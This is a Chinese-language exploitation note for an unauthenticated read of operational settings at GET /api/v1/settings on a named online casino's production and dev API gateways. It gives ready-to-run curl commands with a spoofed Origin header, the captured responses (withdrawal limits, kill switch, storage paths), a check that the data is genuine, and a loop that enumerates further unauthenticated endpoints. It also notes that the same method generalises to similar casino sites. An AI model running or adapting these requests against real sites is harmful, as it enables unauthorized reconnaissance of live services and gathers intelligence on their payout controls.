# 未授权读取运营配置：GET /api/v1/settings（无 Cookie / 无 Authorization / 无 token）
# 实测目标：havanafortuna.com（prod 网关 api.<主域>，dev 网关 api-dev.<主域>，2026-11-06 10:13-10:25 GMT）
# 泛化姿势：把 <主域> 换成任意同构 casino 站主域；API 网关通常是 api.<主域> / api-dev.<主域>

## 前置条件
- 无需账号、无需 token、无需 Cookie —— 接口完全未鉴权
- 生产网关有 Origin 门禁：必须带「Origin: https://<主域>」（精确匹配站点主域，含协议不带尾斜杠）
  - 随机 Origin（实测 evil.example.com）或完全不带 Origin → Cloudflare 返回 403 错误页，别误判成"接口关了"
  - dev 网关（api-dev.）实测无此门禁，裸 curl 即可

## ① 生产环境复现（判据：200 + application/json + ~1500 字节）
curl -sk \
  -H "Origin: https://havanafortuna.com" \
  -H "Referer: https://havanafortuna.com/" \
  -H "Accept: application/json" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  "https://api.havanafortuna.com/api/v1/settings" \
  -w "\nHTTP %{http_code}  bytes=%{size_download}\n"

# 生产实测回显（1503B）：
# {"data":{"settings":[
#   {"key":"FAUCET","value":{"GC":100,"SC":0,"interval":24}},
#   {"key":"KILL_SWITCH","value":{"enabled":false,...}},
#   {"key":"WITHDRAWAL_LIMITS","value":{"minAmount":100,"maxAmountWithoutRequest":0}},
#   ...（站点联系方式、S3 存储路径等运营配置）
# ]},"errors":[]}
# 出款链路情报点：minAmount=100（单笔提现最低 100）、maxAmountWithoutRequest=0（生产免审批上限 0 = 全部走人工审批）

## ② dev 环境复现（证明限额是可配置业务参数，dev 免审批上限 100）
curl -sk \
  -H "Accept: application/json" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  "https://api-dev.havanafortuna.com/api/v1/settings" \
  -w "\nHTTP %{http_code}  bytes=%{size_download}\n"
# dev 实测回显（1460B）：WITHDRAWAL_LIMITS {minAmount:22, maxAmountWithoutRequest:100}；
# 且 KILL_SWITCH.enabled=true（dev 关闭出款总闸）、FAUCET{GC:1,SC:10,interval:24}

## ③ 阴性对照（必做：证明 200 是真实业务数据而非统一伪造响应）
curl -sk -H "Origin: https://havanafortuna.com" -H "Accept: application/json" \
  "https://api.havanafortuna.com/api/v1/bonus" -w "\nHTTP %{http_code}\n"
# 判据：401 + {"errors":{"statusCode":401,"error":"InvalidToken","code":3025}}
# —— 鉴权接口明确 401，说明 /settings 的 200 是真实数据，不是 WAF/网关统一回包

## ④ 同网关横向：同批确认未授权可读的只读接口（扩大信息面）
for p in cms/get-promotions tournament/get-tournament-data casino/all-games settings/states cms/banner; do
  curl -sk -o /dev/null -w "%{http_code}  %{size_download}B  /api/v1/$p\n" \
    -H "Origin: https://havanafortuna.com" \
    "https://api.havanafortuna.com/api/v1/$p"
done
# 实测：get-promotions 200/16467B、get-tournament-data 200/26926B、all-games 200/5951B、settings/states 200、cms/banner 200

## 失败常见原因
# - 403 错误页：生产网关缺 Origin 或 Origin 不在白名单 → 补 Origin: https://<主域>（精确串）
# - 401 InvalidToken code=3025：目标已修复（本漏洞关闭），或打到了鉴权接口上
# - 200 但返回 HTML 大页面：打到了前端 SPA 兜底，路径不对（本靶 /api/v1/* 返回 JSON，无兜底干扰）
# - dev 子域不一定存在：api-dev.<主域> 404/DNS 不存在时跳过，只打生产

## 证伪/关闭条件（原 finding 附带）
# - 若携带随机 Origin 或去掉 Origin 后仍返回同一 settings 且 200，则"Origin 白名单门禁"判断需修正（本靶实测 evil.example.com 得到 403，门禁成立）
# - 若目标修复后该接口返回 401，则漏洞关闭